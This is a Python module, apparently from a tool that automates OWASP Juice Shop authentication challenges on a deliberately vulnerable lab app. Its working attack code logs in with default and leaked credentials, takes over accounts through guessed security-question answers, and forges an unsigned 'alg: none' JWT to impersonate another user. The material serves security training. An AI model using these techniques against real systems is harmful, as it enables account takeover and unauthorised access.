"""Challenge del gruppo auth (A07 Authentication Failures / auth_failure)."""

from __future__ import annotations

import base64
import json
from typing import Any

from . import trasporto
from .trasporto import (
    ChallengeError,
    _fresh_user,
    _request,
    _statuses,
    _url,
)


def _login_credentials(origin: str, ip: str, timeout: float, email: str, password: str) -> str:
    session = trasporto._new_session()
    body = json.dumps({"email": email, "password": password})
    resp = _request(
        session, "POST", _url(origin, "/rest/user/login"), ip, timeout, body=body
    )
    return _statuses([resp.status_code])


def _ch_auth_admin_default(origin: str, ip: str, timeout: float) -> str:
    # Credenziali admin predefinite e non cambiate prima della campagna.
    return _login_credentials(origin, ip, timeout, "admin@juice-sh.op", "admin123")


def _ch_auth_mc_safesearch(origin: str, ip: str, timeout: float) -> str:
    # Password del video "Protect Ya' Passwordz" (Mr. Noodles -> Mr. N00dles).
    return _login_credentials(
        origin, ip, timeout, "mc.safesearch@juice-sh.op", "Mr. N00dles"
    )


def _ch_auth_amy(origin: str, ip: str, timeout: float) -> str:
    # Password padding: K1f più i 21 punti del pattern documentato.
    return _login_credentials(
        origin, ip, timeout, "amy@juice-sh.op", "K1f....................."
    )


def _reset_password(
    origin: str, ip: str, timeout: float, email: str, answer: str,
) -> str:
    session = trasporto._new_session()
    question = _request(
        session, "GET", _url(origin, "/rest/user/security-question", {"email": email}),
        ip, timeout,
    )
    body = json.dumps({
        "email": email,
        "answer": answer,
        "new": "Challenge-Passw0rd!",
        "repeat": "Challenge-Passw0rd!",
    })
    resp = _request(
        session, "POST", _url(origin, "/rest/user/reset-password"), ip, timeout, body=body,
    )
    return _statuses([question.status_code, resp.status_code])


def _ch_auth_reset_jim(origin: str, ip: str, timeout: float) -> str:
    # Meccanismo Forgot Password con risposta di sicurezza di Jim (Samuel).
    return _reset_password(origin, ip, timeout, "jim@juice-sh.op", "Samuel")


def _ch_auth_reset_bender(origin: str, ip: str, timeout: float) -> str:
    # Meccanismo Forgot Password con risposta di sicurezza di Bender.
    return _reset_password(origin, ip, timeout, "bender@juice-sh.op", "Stop'n'Drop")


def _b64url_encode_json(value: dict[str, Any]) -> str:
    raw = json.dumps(value, separators=(",", ":")).encode("utf-8")
    return base64.urlsafe_b64encode(raw).decode("ascii").rstrip("=")


def _b64url_decode_json(part: str) -> dict[str, Any]:
    padded = part + "=" * (-len(part) % 4)
    try:
        raw = base64.urlsafe_b64decode(padded.encode("ascii"))
        data = json.loads(raw)
    except (ValueError, UnicodeDecodeError) as exc:
        raise ChallengeError(f"JWT non decodificabile: {exc}") from exc
    if not isinstance(data, dict):
        raise ChallengeError("JWT con payload non oggetto")
    return data


def _ch_auth_forge_jwt(origin: str, ip: str, timeout: float) -> str:
    # Token `alg: none` con email altrui, poi richiesta autenticata con lo stesso IP.
    session = trasporto._new_session()
    token, _, codes = _fresh_user(session, origin, ip, timeout, "jwt")
    parts = token.split(".")
    if len(parts) < 2:
        raise ChallengeError("JWT di login non valido")
    header = _b64url_decode_json(parts[0])
    payload = _b64url_decode_json(parts[1])
    header["alg"] = "none"
    payload["email"] = "jwtn3d@juice-sh.op"
    forged = f"{_b64url_encode_json(header)}.{_b64url_encode_json(payload)}."
    resp = _request(
        session, "GET", _url(origin, "/rest/user/whoami"), ip, timeout,
        headers={"Authorization": f"Bearer {forged}"},
    )
    codes.append(resp.status_code)
    return _statuses(codes)
